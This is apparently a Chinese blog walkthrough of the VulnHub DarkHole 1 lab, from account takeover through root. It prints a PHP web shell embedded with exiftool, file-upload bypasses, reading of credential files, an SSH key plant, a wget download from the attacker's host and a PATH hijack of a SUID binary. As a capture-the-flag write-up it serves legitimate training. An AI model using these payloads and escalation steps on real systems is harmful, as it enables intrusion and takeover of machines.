---
date: 2024-11-04T23:34:43+08:00
title : 'VulnHub-darkhole1'
categories:
  - Target Machine
tags:
  - vulnhub
---

nmap 和 gobuster 扫描

注册了一个账号，username:ddd password:ddd

抓包分析一下结构

这个逻辑大概是，你首先提供一个有username和password的包，然后发送给服务器。

服务器检验之后给你一个cookie进行储存，用于验证登录

改为:

```text
password=ddddd&id=1
```

没有返回错误

发到爆破模块，然后进行暴力破解，使用这个字典

反向过滤一下爆破结果

可以得到用户名是admin

```text
https://book.hacktricks.xyz/pentesting-web/file-upload
```

用 file.php%0d%0a.png

失败

用 file.png.php

```text
尝试打破文件名限制。有效的扩展名将被截断。恶意 PHP 被留下。AAA<--SNIP-->AAA.php


$ python -c "print ('A' * 232)"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

$ exiftool -Comment="<?php echo 'Command:'; if(\$_POST){system(\$_POST['cmd']);} __halt_compiler();" d.jpg
```

失败

使用最简单的绕过方式，将.php改为.phtml等服务器不能正确检测的后缀名

```text
www-data@darkhole:/var/www$ cat darkhole.sql
-- phpMyAdmin SQL Dump
-- version 5.1.0
-- https://www.phpmyadmin.net/
--
-- Host: 127.0.0.1
-- Generation Time: Jul 17, 2021 at 07:02 PM
-- Server version: 10.4.19-MariaDB
-- PHP Version: 8.0.6

SET SQL_MODE = "NO_AUTO_VALUE_ON_ZERO";
START TRANSACTION;
SET time_zone = "+00:00";


/*!40101 SET @OLD_CHARACTER_SET_CLIENT=@@CHARACTER_SET_CLIENT */;
/*!40101 SET @OLD_CHARACTER_SET_RESULTS=@@CHARACTER_SET_RESULTS */;
/*!40101 SET @OLD_COLLATION_CONNECTION=@@COLLATION_CONNECTION */;
/*!40101 SET NAMES utf8mb4 */;

--
-- Database: `darkhole`
--

-- --------------------------------------------------------

--
-- Table structure for table `users`
--

CREATE TABLE `users` (
  `id` int(11) NOT NULL,
  `username` varchar(40) NOT NULL,
  `email` varchar(40) NOT NULL,
  `password` varchar(50) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;

--
-- Dumping data for table `users`
--

INSERT INTO `users` (`id`, `username`, `email`, `password`) VALUES
(1, 'admin', 'admin@admin.com', 'EWIOEJIOejw@(#I(@djslKJ');

--
-- Indexes for dumped tables
--

--
-- Indexes for table `users`
--
ALTER TABLE `users`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `username` (`username`),
  ADD UNIQUE KEY `email` (`email`);

--
-- AUTO_INCREMENT for dumped tables
--

--
-- AUTO_INCREMENT for table `users`
--
ALTER TABLE `users`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=2;
COMMIT;

/*!40101 SET CHARACTER_SET_CLIENT=@OLD_CHARACTER_SET_CLIENT */;
/*!40101 SET CHARACTER_SET_RESULTS=@OLD_CHARACTER_SET_RESULTS */;
/*!40101 SET COLLATION_CONNECTION=@OLD_COLLATION_CONNECTION */;

www-data@darkhole:/var/www/html/config$ cat database.php
<?php
$connect = new mysqli("localhost",'john','john','darkhole');

www-data@darkhole:/var/www/html/config$ mysql -u john -p
Enter password: john


Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 11
Server version: 8.0.25-0ubuntu0.20.04.1 (Ubuntu)

Copyright (c) 2000, 2021, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql>
```

后来一番查找没啥东西。

```text
www-data@darkhole:/home$ ls -la
total 16
drwxr-xr-x  4 root     root     4096 Jul 16  2021 .
drwxr-xr-x 20 root     root     4096 Jul 15  2021 ..
drwxr-xr-x  4 darkhole darkhole 4096 Jul 17  2021 darkhole
drwxrwxrwx  5 john     john     4096 Jul 17  2021 john
```

john权限很奇怪

```text
www-data@darkhole:/home/john$ ./toto
uid=1001(john) gid=33(www-data) groups=33(www-data)
```

显示id

suid权限

作用：让普通用户临时拥有该文件的属主的执行权限，suid权限只能应用在二进制可执行文件（命令）上，而且suid权限只能设置在属主位置上。

suid权限使用s表示，增加权限u+s，移除权限u-s；

suid权限也可以使用数字形式表示，0表示去除suid权限，4表示添加suid权限，而且是在原权限的数字表达形式开头加0或4，如：0755移除suid权限，4755添加suid权限。

```text
————————————————
```

版权声明：本文为博主原创文章，遵循 CC 4.0 BY-SA 版权协议，转载请附上原文出处链接和本声明。

原文链接：https://blog.csdn.net/MssGuo/article/details/120754324

```text
www-data@darkhole:/home/john$ ls -lah
total 72K
drwxrwxrwx 5 john john     4.0K Jul 17  2021 .
drwxr-xr-x 4 root root     4.0K Jul 16  2021 ..
-rw------- 1 john john     1.7K Jul 17  2021 .bash_history
-rw-r--r-- 1 john john      220 Jul 16  2021 .bash_logout
-rw-r--r-- 1 john john     3.7K Jul 16  2021 .bashrc
drwx------ 2 john john     4.0K Jul 17  2021 .cache
drwxrwxr-x 3 john john     4.0K Jul 17  2021 .local
-rw------- 1 john john       37 Jul 17  2021 .mysql_history
-rw-r--r-- 1 john john      807 Jul 16  2021 .profile
drwxrwx--- 2 john www-data 4.0K Jul 17  2021 .ssh
-rwxrwx--- 1 john john        1 Jul 17  2021 file.py
-rwxrwx--- 1 john john        8 Jul 17  2021 password
-rwsr-xr-x 1 root root      17K Jul 17  2021 toto
-rw-rw---- 1 john john       24 Jul 17  2021 user.txt

www-data@darkhole:/home/john/.ssh$ ls
id_rsa  id_rsa.pub  known_hosts

www-data@darkhole:/home/john/.ssh$ echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKeBVht8CHj/73aZtAmFtWou3seJ+REyl3VqxFRGiXl3 dingtom@kali" > authorized_keys
```

ssh失败

我们尝试suid

看起来像是运行了id，我们进行一下劫持

```text
www-data@darkhole:/home/john/.ssh$ echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin
www-data@darkhole:/home/john$ export PATH=/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin
www-data@darkhole:/home/john$ echo $PATH
/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin
www-data@darkhole:/home/john$ echo "/bin/bash" > /tmp/id
www-data@darkhole:/home/john$ chmod +x /tmp/id
www-data@darkhole:/home/john$ ls -la /tmp/id
-rwxrwxrwx 1 www-data www-data 10 Nov  5 10:15 /tmp/id

www-data@darkhole:/home/john$ wget http://192.168.91.136:1234/busybox_64
--2024-11-05 10:19:45--  http://192.168.91.136:1234/busybox_64
Connecting to 192.168.91.136:1234... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1131168 (1.1M) [application/octet-stream]
Saving to: ‘busybox_64’

busybox_64          100%[===================>]   1.08M  --.-KB/s    in 0.003s

2024-11-05 10:19:45 (367 MB/s) - ‘busybox_64’ saved [1131168/1131168]


www-data@darkhole:/home/john$ ./toto
john@darkhole:/home/john$

www-data@darkhole:/home/john$ ./busybox_64 strings toto
/lib64/ld-linux-x86-64.so.2
libc.so.6
setuid
system
__cxa_finalize
setgid
__libc_start_main
GLIBC_2.2.5
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
u+UH
[]A\A]A^A_
:*3$"
GCC: (Ubuntu 9.3.0-17ubuntu1~20.04) 9.3.0
crtstuff.c
deregister_tm_clones
__do_global_dtors_aux
completed.8060
__do_global_dtors_aux_fini_array_entry
frame_dummy
__frame_dummy_init_array_entry
demo.c
__FRAME_END__
__init_array_end
_DYNAMIC
__init_array_start
__GNU_EH_FRAME_HDR
_GLOBAL_OFFSET_TABLE_
__libc_csu_fini
_ITM_deregisterTMCloneTable
_edata
system@@GLIBC_2.2.5
__libc_start_main@@GLIBC_2.2.5
__data_start
__gmon_start__
__dso_handle
_IO_stdin_used
__libc_csu_init
__bss_start
main
setgid@@GLIBC_2.2.5
__TMC_END__
_ITM_registerTMCloneTable
setuid@@GLIBC_2.2.5
__cxa_finalize@@GLIBC_2.2.5
.symtab
.strtab
.shstrtab
.interp
.note.gnu.property
.note.gnu.build-id
.note.ABI-tag
.gnu.hash
.dynsym
.dynstr
.gnu.version
.gnu.version_r
.rela.dyn
.rela.plt
.init
.plt.got
.plt.sec
.text
.fini
.rodata
.eh_frame_hdr
.eh_frame
.init_array
.fini_array
.dynamic
.data
.bss
.comment
```

1. 常见库和函数

/lib64/ld-linux-x86-64.so.2：这是动态链接器的路径，用于加载和启动程序所需的共享库。

libc.so.6：标准 C 库 (glibc) 的共享库文件，这是 Linux 系统中大多数 C 程序都会依赖的库。

setuid、setgid：这些是用于修改进程用户 ID 和组 ID 的函数，通常用在特权管理或访问控制中，具有一定的安全意义。

system：这是一个在 C 中用于执行 shell 命令的函数，存在一定的安全风险，容易受到输入控制不严的攻击。

__cxa_finalize 和 __libc_start_main：这些是程序初始化和清理的函数，通常由 glibc 管理。

2. GLIBC 版本和函数标签

GLIBC_2.2.5：标记了使用的 GLIBC 版本。这里的版本是 2.2.5，是一个较旧的 GLIBC 版本，表示此程序可能在一个较早版本的 Linux 系统上编译。

system@@GLIBC_2.2.5、setuid@@GLIBC_2.2.5 等：这些表示程序中使用的函数版本符合 GLIBC 2.2.5 API 规范。

3. 编译器信息

GCC: (Ubuntu 9.3.0-17ubuntu1~20.04) 9.3.0：这是编译程序时使用的 GCC 版本。这里是 GCC 9.3.0，这是 Ubuntu 20.04 默认的 GCC 版本。

4. 文件和符号相关信息

rtstuff.c：这是 C 运行时文件的组成部分，通常包含全局构造函数和析构函数的初始化代码。crtstuff.c 中定义的函数和对象用于处理全局对象的构造和析构。

deregister_tm_clones 和 __do_global_dtors_aux：这些是全局析构函数，用于清理程序退出时的全局对象。

frame_dummy 和 __frame_dummy_init_array_entry：这些是 GCC 编译器的框架相关的符号，用于初始化堆栈或框架。

demo.c：可能是一个用户编写的源文件的名称。

5. ELF 段和节信息

_INIT, _TEXT, _DATA, _BSS：这些是 ELF 文件中常见的段。

.text：代码段，包含程序的实际指令。

.data：初始化过的数据段，包含程序运行时的已初始化的全局变量。

.bss：未初始化的数据段，用于静态分配的全局或静态变量。

.rodata：只读数据段，通常用于常量和字符串。

.symtab、.strtab、.shstrtab**：符号表和字符串表，用于存储符号信息和字符串。

.dynamic、.dynsym、.dynstr**：这些是动态链接所需的段，用于记录动态符号和字符串。

6. 特殊函数和标记

__gmon_start__：GNU 编译器插入的监控初始化函数，用于支持程序的性能分析。

_ITM_deregisterTMCloneTable 和 _ITM_registerTMCloneTable：这些是事务内存函数，通常用于支持并发和事务管理。

7. 程序入口和初始化

main：程序的主函数入口。

__libc_csu_init 和 __libc_csu_fini：初始化和清理函数，在程序主函数之前和之后运行，用于设置全局环境或清理资源。

总结

这段内容描述了一个编译后的 C/C++ 程序的结构和依赖关系，从中可以看出：

程序使用了一些标准库函数（如 system 和 setuid）。

使用的编译器是 GCC 9.3.0。

目标平台依赖于 GLIBC 2.2.5，程序可能在较旧的 Linux 发行版上运行。

该程序依赖 C 运行时环境（crtstuff.c 等）。

这类信息通常通过工具（如 readelf、objdump 或 strings）从 ELF 二进制文件中提取，用于分析程序的结构、依赖和行为。

```text
www-data@darkhole:/home/john$ ./toto
john@darkhole:/home/john$ id
ohn@darkhole:/home/john$ ./password
./password: line 1: root123: command not found
john@darkhole:/home/john$ cat password
root123
john@darkhole:/home/john$ su
Password: root123

su: Authentication failure
john@darkhole:/home/john$ su darkhole
Password: root123

john@darkhole:/home/john$ su darkhole
Password: root123

darkhole@darkhole:~$ sudo -l
[sudo] password for darkhole: root123

Matching Defaults entries for darkhole on darkhole:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User darkhole may run the following commands on darkhole:
    (ALL : ALL) ALL
darkhole@darkhole:~$ sudo su
root@darkhole:/home/darkhole# id
uid=0(root) gid=0(root) groups=0(root)
root@darkhole:/home/darkhole# cd ~
root@darkhole:~# ls
root.txt  snap
root@darkhole:/home/john# cat user.txt
DarkHole{You_Can_DO_It}
root@darkhole:~# cat root.txt
DarkHole{You_Are_Legend}
```
